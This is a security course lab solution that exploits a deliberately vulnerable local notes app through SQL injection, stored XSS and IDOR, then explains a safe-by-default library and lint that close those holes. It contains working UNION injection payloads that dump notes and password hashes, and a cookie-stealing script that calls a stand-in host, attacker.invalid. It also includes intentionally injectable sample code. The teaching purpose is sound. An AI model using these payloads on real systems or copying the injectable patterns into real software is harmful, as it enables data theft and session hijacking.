# Solution — Lab 26.A Paved road (kill three bug classes with one library)

> **Spoiler warning.** Full answer below. Try the exploits and design your own `saferoad` API (LAB.md step 6) before reading sections 4-5.
> **Time to follow along:** 60-90 minutes.
> **Where to run it:** the lab directory, `modules/26-security-architecture/labs/paved-road`. Python 3.10+ stdlib and `curl`. Servers bind to `127.0.0.1` on ports **23001** (vulnerable) and **23002** (patched). Works the same on Linux, macOS and `make lab-shell`.
> Session tokens are random and the `Date:` headers will differ; everything else should match.

---

## 1. The bug in one paragraph

`vulnerable/app.py` is a normal-looking notes service with three bugs, each a decision one engineer got wrong by hand. **SQLi** (line ~119): `/search` builds `f"... WHERE owner_id = {user['id']} AND title LIKE '%{q}%'"`, so a `'` in `q` escapes the string literal and the attacker writes SQL. **Stored XSS** (line ~137): `/notes/<id>` renders `NOTE_PAGE.format(title=..., body=...)` and `str.format` does no HTML escaping. **IDOR** (same handler): the note is fetched by ID and returned without checking `row[1] == user["id"]`. The *lesson* is that you don't fix these by patching three lines; you give engineers a library (`patched/saferoad.py`) where the unsafe version can't be written, and a lint (`guard/no_raw_sql.py`) that makes leaving the road visible.

## 2. Background you need

Module README **3. Secure-by-default and paved roads** (`../../README.md`), sections 3.1-3.7. Also Module 07 (SQL injection), Module 08 (XSS), Module 09 (authorization/IDOR).

```
 vulnerable: the engineer must remember, in every handler, every time

   request ─► handler ─┬─ f"...'{q}'..." ───────────────► sqlite    (SQL text built from input)
                       ├─ "<h1>{title}</h1>".format() ──► browser   (HTML built from input)
                       └─ fetch note by id ─────────────► response  (authz check forgotten)

 patched: the platform does it once, product code can't opt out by accident

   request ─► Router (refuses routes without an authz decision)
               └─► @requires("read","note",loader)  ── load + policy check, 404 on deny
                     └─► handler
                           ├─ select(NOTES).where(...)  ─► Database (accepts Query only; values = ? params)
                           └─ NOTE_PAGE.render(...)     ─► html_response (accepts Markup only) + CSP headers
```

## 3. Step-by-step walkthrough

### Step 1 — Start both servers

```bash
# dir: modules/26-security-architecture/labs/paved-road
python3 vulnerable/app.py 23001 &
(cd patched && python3 app.py 23002 &)
ps -eo pid,args | grep -E "app.py 2300[12]" | grep -v grep
```

```
vulnerable notes app on http://127.0.0.1:23001
patched notes app on http://127.0.0.1:23002
 4671 python3 vulnerable/app.py 23001
 4674 python3 app.py 23002
```

Note the two PIDs; you'll `kill` them at the end. The patched app must start from inside `patched/` because it does `from saferoad import ...`.

### Step 2 — Recon as alice

```bash
# dir: any (curl only)
B=http://127.0.0.1:23001
curl -s -X POST $B/login -d '{"username":"alice","password":"alice-pw"}'; echo
TOK=$(curl -s -X POST $B/login -d '{"username":"alice","password":"alice-pw"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')
curl -s -X POST $B/notes -H "Authorization: Bearer $TOK" -d '{"title":"todo","body":"call mom"}'; echo
curl -s "$B/search?q=o" -H "Authorization: Bearer $TOK"; echo
```

```
{"token": "239245c1a20d1b9c0fef5c42efe95f6f"}
{"id": 3}
[{"id": 1, "title": "groceries", "body": "milk, eggs"}, {"id": 3, "title": "todo", "body": "call mom"}]
```

Search is scoped to alice's notes (`owner_id = 1`), so bob's note 2 doesn't appear. Now list the places in `vulnerable/app.py` where untrusted data meets an interpreter or an object is fetched by ID:

| Where | Untrusted data | Sink | Safe? |
|---|---|---|---|
| `POST /login` | username, password | SQL | yes, `?` params |
| `POST /notes` | title, body | SQL INSERT | yes, `?` params (one engineer remembered) |
| `GET /search` | `q` | SQL via f-string | **no → SQLi** |
| `GET /notes/<id>` | `id` | SQL | yes, `?` param |
| `GET /notes/<id>` | stored title/body | HTML via `.format()` | **no → stored XSS** |
| `GET /notes/<id>` | `id` (object reference) | returns the row | **no owner check → IDOR** |

### Step 3 — SQL injection

First, break the query with a single quote:

```bash
curl -s "$B/search?q=%27" -H "Authorization: Bearer $TOK"; echo
```

```
{"error": "unrecognized token: \"'\""}
```

A raw SQLite error: proof that our `'` reached the SQL parser (and bug 1b: DB errors leak to the client). Now the UNION:

```bash
curl -s -G "$B/search" --data-urlencode "q=zzz' UNION SELECT id, title, body FROM notes --" -H "Authorization: Bearer $TOK"; echo
```

```
[{"id": 1, "title": "groceries", "body": "milk, eggs"}, {"id": 2, "title": "bob private", "body": "FLAG{bob-private-note}"}, {"id": 3, "title": "todo", "body": "call mom"}]
```

Bob's flag. What the database actually ran:

```
SELECT id, title, body FROM notes WHERE owner_id = 1 AND title LIKE '%zzz' UNION SELECT id, title, body FROM notes --%'
                                                                  └──┬──┘ └──────────────┬─────────────────┘ └┬┘
                                                     our ' closes the string   our query: every note       comments out %'
```

The left side matches nothing (`zzz`), the UNION adds every row of `notes`, and `--` comments out the trailing `%'`. Both sides return 3 columns, which UNION requires. The same trick reads other tables:

```bash
curl -s -G "$B/search" --data-urlencode "q=zzz' UNION SELECT id, username, pw FROM users --" -H "Authorization: Bearer $TOK"; echo
```

```
[{"id": 1, "title": "alice", "body": "cefd4bcd86ca3d6d9d1064593870b4cd4fdb3fef0136b1c43684cb7f58a29036"}, {"id": 2, "title": "bob", "body": "a023c4e07c00f0beb6f452a7da3699d38b42c3527ff00d9a9c65a65f254e768f"}]
```

Unsalted SHA-256 password hashes for every user (crackable offline; Module 05 section 4).

### Step 4 — Stored XSS

```bash
curl -s -X POST $B/notes -H "Authorization: Bearer $TOK" -d '{"title":"<script>alert(document.domain)</script>","body":"x"}'; echo
curl -s -i $B/notes/4 -H "Authorization: Bearer $TOK"; echo
```

```
{"id": 4}
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.13.18
Date: Wed, 23 Dec 2026 20:29:23 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 114

<!doctype html><html><body><h1><script>alert(document.domain)</script></h1><div class='body'>x</div></body></html>
```

The `<script>` tag comes back byte for byte in a `text/html` response with no CSP: any browser viewing note 4 runs it. (Use the id your `POST` returned.) "Stored" because the payload persists in the database and fires for whoever views it later: an admin, a shared-note recipient.

### Step 5 — IDOR

```bash
curl -s -i $B/notes/2 -H "Authorization: Bearer $TOK"; echo
```

```
HTTP/1.0 200 OK
...
Content-Type: text/html; charset=utf-8
Content-Length: 107

<!doctype html><html><body><h1>bob private</h1><div class='body'>FLAG{bob-private-note}</div></body></html>
```

Alice is authenticated (no token gives `401 login required`), but nothing checks she's *authorized* for note 2. Authentication ≠ authorization.

### Step 6 — Run the provided exploit against both

```bash
# dir: modules/26-security-architecture/labs/paved-road
python3 exploit/exploit.py http://127.0.0.1:23001 all; echo rc=$?
python3 exploit/exploit.py http://127.0.0.1:23002 all; echo rc=$?
```

```
[sqli] status=200 leaked_bob_note=True
[xss] status=200 raw_script_in_page=True
[idor] status=200 read_bob_note=True
EXPLOIT SUCCEEDED
rc=0
[sqli] status=200 leaked_bob_note=False
[xss] status=200 raw_script_in_page=False
[idor] status=404 read_bob_note=False
EXPLOIT FAILED
rc=1
```

### Step 7 — Repeat by hand against the patched app

```bash
B=http://127.0.0.1:23002
TOK=$(curl -s -X POST $B/login -d '{"username":"alice","password":"alice-pw"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')
curl -s -X POST $B/notes -H "Authorization: Bearer $TOK" -d '{"title":"todo","body":"call mom"}'; echo
curl -s "$B/search?q=%27" -H "Authorization: Bearer $TOK"; echo
curl -s -G "$B/search" --data-urlencode "q=zzz' UNION SELECT id, title, body FROM notes --" -H "Authorization: Bearer $TOK"; echo
curl -s "$B/search?q=%25" -H "Authorization: Bearer $TOK"; echo
```

```
{"id": 3}
[]
[]
[]
```

A lone `'`, the UNION payload and a bare `%` all return nothing: they are searched for **literally** as title substrings. The `%` case matters: without LIKE-escaping, `q=%` would match every one of alice's notes (harmless here, but a classic "search returns everything" leak).

```bash
curl -s -X POST $B/notes -H "Authorization: Bearer $TOK" -d '{"title":"<script>alert(document.domain)</script>","body":"x"}'; echo
curl -s -i $B/notes/4 -H "Authorization: Bearer $TOK"; echo
```

```
{"id": 4}
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.13.18
Date: Wed, 23 Dec 2026 20:29:30 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 126
Content-Security-Policy: default-src 'none'; style-src 'self'; frame-ancestors 'none'
X-Content-Type-Options: nosniff
Referrer-Policy: no-referrer
Cache-Control: no-store

<!doctype html><html><body><h1>&lt;script&gt;alert(document.domain)&lt;/script&gt;</h1><div class='body'>x</div></body></html>
```

Escaped to `&lt;script&gt;` (renders as visible text), **plus** a CSP that would block inline script even if escaping were missed.

```bash
curl -s -i $B/notes/2 -H "Authorization: Bearer $TOK"; echo
curl -s -i $B/notes/999 -H "Authorization: Bearer $TOK"; echo
```

```
HTTP/1.0 404 Not Found
...
{"error": "not found"}
HTTP/1.0 404 Not Found
...
{"error": "not found"}
```

Bob's note and a note that doesn't exist get the **identical** response, so alice can't even learn which IDs exist.

### Step 8 — See the paved road's guarantees directly

```bash
# dir: modules/26-security-architecture/labs/paved-road/patched
cd patched && python3 - <<'EOF'
from saferoad import *
NOTES = Table("notes", id=int, owner_id=int, title=str, body=str)
q = select(NOTES, NOTES.c.id, NOTES.c.title).where((NOTES.c.owner_id == 1) & NOTES.c.title.contains("zzz' UNION SELECT id, title, body FROM notes --"))
print(q.build())
print(select(NOTES).where(NOTES.c.title.contains("100%_off")).build())
for bad in [lambda: NOTES.c.owner_id == "1 OR 1=1", lambda: Database().fetchall("SELECT * FROM notes"), lambda: select(NOTES).where("1=1"), lambda: html_response("<b>hi</b>")]:
    try: bad()
    except Exception as e: print(type(e).__name__+":", e)
print(HtmlTemplate("<h1>$t</h1>").render(t="<script>x</script>"), "|", HtmlTemplate("<h1>$t</h1>").render(t=Markup("<b>ok</b>")))
print(is_allowed({"id":1},"note","delete",{"owner_id":1}))
EOF
cd ..
```

```
('SELECT "notes"."id", "notes"."title" FROM "notes" WHERE ("notes"."owner_id" = ?) AND ("notes"."title" LIKE ? ESCAPE \'\\\')', (1, "%zzz' UNION SELECT id, title, body FROM notes --%"))
('SELECT "notes"."id", "notes"."owner_id", "notes"."title", "notes"."body" FROM "notes" WHERE "notes"."title" LIKE ? ESCAPE \'\\\'', ('%100\\%\\_off%',))
TypeError: notes.owner_id expects int, got str
TypeError: raw SQL strings are not accepted; build the query with saferoad.select/insert
TypeError: where() takes a Cond built from columns, not a string
TypeError: html_response() takes Markup (render it through HtmlTemplate)
<h1>&lt;script&gt;x&lt;/script&gt;</h1> | <h1><b>ok</b></h1>
False
```

Line by line: (1) the SQL text contains only `?`; the payload lives in the parameter tuple, where SQLite treats it as data. (2) `%` and `_` in the value are escaped for LIKE. (3) A string where an `int` belongs is rejected before the DB. (4)-(5) Raw SQL strings are refused at every entry point. (6) You can't send an unescaped `str` as HTML. (7) Escaping is the default; `Markup` is the explicit, greppable opt-out. (8) `("note","delete")` has no registered policy, so it's denied.

### Step 9 — Run the guardrail

```bash
# dir: modules/26-security-architecture/labs/paved-road
python3 guard/no_raw_sql.py vulnerable/; echo rc=$?
python3 guard/no_raw_sql.py patched/; echo rc=$?
```

```
vulnerable/app.py:122: dynamic SQL passed to .execute(); use saferoad.select/insert (see modules/26-security-architecture/README.md#3-secure-by-default-and-paved-roads)
no_raw_sql: 1 violation(s) in 1 file(s)
rc=1
no_raw_sql: 0 violation(s) in 2 file(s)
rc=0
```

Line 122 is `rows = DB.execute(sql).fetchall()`; the guard knew `sql` was tainted because it was assigned from an f-string on line 119. The parameterized `execute("... ?", (...))` calls in the same file are fine. The message links to the module README's section 3, *Secure-by-default and paved roads*: a lint that tells you *what to do instead* gets fixed, one that only says "no" gets suppressed.

Besides f-strings, `+`, `%` and `.format`, the guard also flags `" ".join([...])` with any non-constant part, and taints a variable that is extended with `sql += <non-constant>`. But it is a heuristic, not a proof. Save this as `sneaky.py` in a scratch directory **outside** the lab (never inside `vulnerable/` or `patched/`, which `test.sh` scans):

```python
import sqlite3
db = sqlite3.connect(":memory:")
def build(q):
    return "SELECT * FROM notes WHERE id = " + q
def search(q):
    db.execute(build(q))                         # helper function: not followed
    sql = "SELECT * FROM notes WHERE title LIKE '%"
    sql += q + "%'"                              # AugAssign: tracked
    query = sql
    db.execute(query)                            # alias of a tainted name: not tracked
    db.execute(sql)                              # caught
    db.execute(" ".join(["SELECT * FROM notes WHERE id =", q]))   # str.join: caught
```

```bash
# dir: your scratch directory containing sneaky.py
python3 <path-to-repo>/modules/26-security-architecture/labs/paved-road/guard/no_raw_sql.py sneaky.py; echo rc=$?
```

```
sneaky.py:11: dynamic SQL passed to .execute(); use saferoad.select/insert (see modules/26-security-architecture/README.md#3-secure-by-default-and-paved-roads)
sneaky.py:12: dynamic SQL passed to .execute(); use saferoad.select/insert (see modules/26-security-architecture/README.md#3-secure-by-default-and-paved-roads)
no_raw_sql: 2 violation(s) in 1 file(s)
rc=1
```

Lines 11 (`sql` was tainted by the `+=` on line 8) and 12 (`str.join`) are caught. Lines 6 and 10 are just as injectable and pass: the guard doesn't look inside helper functions (`build(q)` returns concatenated SQL), and it doesn't follow aliases (`query = sql` copies a tainted value into a name it never marked). That's why the real defense is the library design (`Database` refuses strings) plus banning `import sqlite3` outside `saferoad.py`; the lint just makes the common mistake loud.

### Step 10 — Stop the servers

```bash
kill 4671 4674          # use YOUR pids from Step 1
ps -eo pid,args | grep -E "app.py 2300[12]" | grep -v grep; echo stopped
```

```
stopped
```

## 4. The exploit, explained line by line

File: `exploit/exploit.py`.

```python
FLAG = "FLAG{bob-private-note}"
XSS = "<script>fetch('//attacker.invalid/?c='+document.cookie)</script>"
```
Success criteria: seeing bob's flag (SQLi, IDOR) or our script coming back verbatim (XSS). The XSS payload is a realistic cookie stealer pointed at a reserved `.invalid` domain.

```python
def login(base):
    code, body = req(base, "POST", "/login", body={"username": "alice", "password": "alice-pw"})
```
Every check runs as alice, a legitimate low-privilege user. All three are "authenticated attacker" bugs.

```python
def sqli(base, tok):
    q = "zzz' UNION SELECT id, title, body FROM notes --"
    code, body = req(base, "GET", "/search?q=" + urllib.parse.quote(q), tok)
    hit = code == 200 and FLAG in body
```
Same payload as Step 3, URL-encoded. Against patched, the search runs fine (200) but returns `[]`, so `hit` is False.

```python
def xss(base, tok):
    code, body = req(base, "POST", "/notes", tok, {"title": XSS, "body": "hello"})
    nid = json.loads(body)["id"]
    code, page = req(base, "GET", f"/notes/{nid}", tok)
    hit = code == 200 and XSS in page  # raw, unescaped script tag in HTML
```
Store, then view our *own* note (so IDOR isn't needed). Proof of XSS without a browser: the exact bytes come back in HTML (LAB.md Hint 2). Patched returns 200 but `&lt;script&gt;...`, so the raw string isn't in the page.

```python
def idor(base, tok):
    code, page = req(base, "GET", "/notes/2", tok)  # note 2 belongs to bob
    hit = code == 200 and FLAG in page
```
Direct object reference. Patched: 404.

```python
    results = [checks[n](base, tok) for n in names]
    if all(results):
        print("EXPLOIT SUCCEEDED")
```
With `all`, success needs **every** check to work; `test.sh` runs each check separately so one failure doesn't hide another.

## 5. The fix, explained

The handlers side by side:

```diff
 # /search
-q = parse_qs(u.query).get("q", [""])[0]
-sql = f"SELECT id, title, body FROM notes WHERE owner_id = {user['id']} AND title LIKE '%{q}%'"
-rows = DB.execute(sql).fetchall()
+@router.route("GET", "/search")
+@authenticated
+def search(ctx):
+    rows = db.fetchall(
+        select(NOTES, NOTES.c.id, NOTES.c.title, NOTES.c.body).where(
+            (NOTES.c.owner_id == ctx.user["id"]) & NOTES.c.title.contains(ctx.arg("q"))))

 # /notes/<id>
-row = DB.execute("SELECT id, owner_id, title, body FROM notes WHERE id = ?", (int(m[1]),)).fetchone()
-# BUG 2: no check that row[1] == user["id"]  (IDOR)
-return self.send(200, NOTE_PAGE.format(title=row[2], body=row[3]), "text/html; charset=utf-8")
+@policy("note", "read")
+def can_read_note(user, note) -> bool:
+    return note["owner_id"] == user["id"]
+
+@router.route("GET", r"/notes/(?P<note_id>\d+)")
+@requires("read", "note", loader=load_note)
+def show_note(ctx, note_id):
+    note = ctx.resource  # already loaded AND authorized
+    return html_response(NOTE_PAGE.render(title=note["title"], body=note["body"]))
```

| Bug class | Mechanism in `saferoad.py` | Why it closes the *class*, not just this bug |
|---|---|---|
| SQLi | `Column.__eq__`/`contains` return `Cond(sql_with_?, [params])`; `Database._run` raises on anything but a `Query`; identifiers come only from `Table(...)` declared in code and validated by `_IDENT` | There's no API that puts a value into SQL text. An engineer would have to import `sqlite3` themselves (that's what the guard and an import ban are for). |
| SQLi (types) | `Column.check()` | `owner_id == "1 OR 1=1"` raises `TypeError` before reaching SQLite. |
| XSS | `HtmlTemplate.render` runs `html.escape(str(v), quote=True)` on every value not already `Markup`; `html_response` only accepts `Markup` | Escaping is the default; the only way to emit raw HTML is the explicit, greppable `Markup(...)`. |
| XSS (layer 2) | `SECURITY_HEADERS` on every response: CSP `default-src 'none'`, `nosniff` | Even a missed escape can't run inline script. |
| IDOR | `@requires` loads the object and calls `is_allowed` **before** the handler; `is_allowed` denies if no policy, no user, the rule raises, or returns anything but literal `True` | Deny by default; rules live in one registry you can review. |
| IDOR (enumeration) | Deny → `NotFound()` (404) | Same response as a nonexistent ID. |
| Forgotten authz | `Router.add` raises unless the handler has `_authz` (set by `@requires`/`@authenticated`/`@public`) | Forgetting authz is a startup crash, the cheapest place to find it. |
| Error leaks | `_dispatch` maps `TypeError/ValueError/KeyError` to a generic `400 bad request`, and rejects a POST body that isn't a JSON object with the same 400 | No more SQLite error text in responses, and no dropped connections on odd input. |

The body check is easy to see with the patched server running (Step 1):

```bash
P=http://127.0.0.1:23002
curl -s -w ' HTTP %{http_code}\n' -X POST $P/login -d '[1,2]'
curl -s -w ' HTTP %{http_code}\n' -X POST $P/login -d '"alice"'
```

```
{"error": "bad request"} HTTP 400
{"error": "bad request"} HTTP 400
```

**What it still does NOT cover:**
- **Wrong policy logic.** `return True` in `can_read_note` reintroduces IDOR; the library can't know your business rules.
- **Other HTML contexts.** `html.escape` is right for element bodies and quoted attributes, not for `<script>` blocks, `href="javascript:..."`, or CSS. Use context-aware templating.
- **`Markup()` misuse** and `@public` misuse: they're the escape hatches; track them in review.
- **Bypasses the lint misses** (Step 9: SQL built in a helper function, a tainted value copied to a new name, a second DB driver). Ban `import sqlite3` outside the library.
- **Business-logic bugs**, CSRF (tokens are bearer headers here, so not an issue for this API, but a cookie-based version would need it), weak password hashing (still SHA-256, see the code comment).
- **Errors the library didn't anticipate.** `_dispatch` checks that a POST body is a JSON object before any handler sees it, so `[1,2]` or `"alice"` gets a clean 400 (earlier versions let `ctx.body.get` raise `AttributeError` and dropped the connection). An exception type nobody listed would still escape the mapping; a production framework adds a final catch-all that returns a generic 500 and logs the details server-side.

## 6. Verify

```bash
# dir: modules/26-security-architecture/labs/paved-road
bash test.sh; echo rc=$?
```

```
[sqli] status=200 leaked_bob_note=True
EXPLOIT SUCCEEDED
PASS: sqli succeeds against vulnerable
[sqli] status=200 leaked_bob_note=False
EXPLOIT FAILED
PASS: sqli blocked by patched
[xss] status=200 raw_script_in_page=True
EXPLOIT SUCCEEDED
PASS: xss succeeds against vulnerable
[xss] status=200 raw_script_in_page=False
EXPLOIT FAILED
PASS: xss blocked by patched
[idor] status=200 read_bob_note=True
EXPLOIT SUCCEEDED
PASS: idor succeeds against vulnerable
[idor] status=404 read_bob_note=False
EXPLOIT FAILED
PASS: idor blocked by patched
non-object JSON bodies -> [400, 400, 400]
PASS: patched rejects non-object JSON bodies with 400
PASS: guard flags raw SQL in vulnerable/
no_raw_sql: 0 violation(s) in 2 file(s)
PASS: guard accepts patched/
router refused: route GET /admin -> <lambda> has no authz decision; decorate it with @requires, @authenticated or @public
PASS: router refuses routes without an authz decision
ALL CHECKS PASSED
rc=0
```

`test.sh` starts its own servers on 23001/23002 and kills them on exit. **Stop your Step 1 servers first**, or it will fail to bind (see below).

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `OSError: [Errno 98] Address already in use` / `test.sh` says a server didn't start or behaves oddly | Your manual servers from Step 1 still hold 23001/23002 | `kill <pid>` (Step 10), or `lsof -i :23001` to find it |
| `ModuleNotFoundError: No module named 'saferoad'` | Started the patched app from the lab dir | `cd patched && python3 app.py 23002` |
| SQLi returns `{"error": "SELECTs to the left and right of UNION do not have the same number of result columns"}` | Wrong column count | Select exactly 3 columns (`id, title, body`) |
| SQLi returns a syntax error near `%` | Forgot the `--` comment | End the payload with ` --` so the trailing `%'` is ignored |
| Payload with spaces/quotes gets mangled | Not URL-encoded | Use `curl -G --data-urlencode "q=..."` |
| `{"error": "login required"}` | Missing/expired token (servers keep sessions in memory; a restart invalidates them) | Re-run the login line and `TOK=...` |
| XSS note id isn't 4 | You created more/fewer notes | Use the `id` your `POST /notes` returned |
| `curl: (52) Empty reply from server` on patched `POST /notes` | Body was valid JSON but not an object | Send a JSON object `{"title":..., "body":...}` (see section 5) |

## 8. Check your understanding

<details><summary>1. Why does <code>saferoad</code> treat identifiers (table/column names) differently from values?</summary>

Values can be bound parameters (`?`), which SQLite never parses as SQL. Identifiers can't be parameterized in SQL, so they must come from a fixed allow-list. `saferoad` makes that the schema declared in code (`Table(...)`), validated with a strict regex, and never taken from requests.
</details>

<details><summary>2. Why return 404 instead of 403 when alice requests bob's note?</summary>

A 403 confirms the object exists, letting an attacker enumerate valid IDs (and sometimes infer data). Returning the same 404 as a missing object reveals nothing.
</details>

<details><summary>3. The router crashes at startup if a route lacks an authz decorator. Why is that better than logging a warning?</summary>

A crash can't be ignored and is caught in the developer's first local run or CI, before deployment. Warnings get lost. It also forces an *explicit* decision: even public routes must say `@public`, which is greppable and reviewable.
</details>

<details><summary>4. If escaping already stops the XSS, why also send <code>Content-Security-Policy: default-src 'none'</code>?</summary>

Defense in depth. If someone misuses `Markup()`, adds a new template context the escaper doesn't handle, or a future bug skips the template, CSP still blocks inline script execution and outbound fetches.
</details>

<details><summary>5. Give one way to reintroduce each bug class while staying "on the road".</summary>

SQLi: wrap request input in a Table/Column name built dynamically (if you add an API for that) or open your own `sqlite3` connection. XSS: `Markup(user_input)`, or put a value inside a `<script>` block / `href`. IDOR: a policy that returns `True`, or mark the route `@authenticated` and query by ID without scoping to `ctx.user`.
</details>
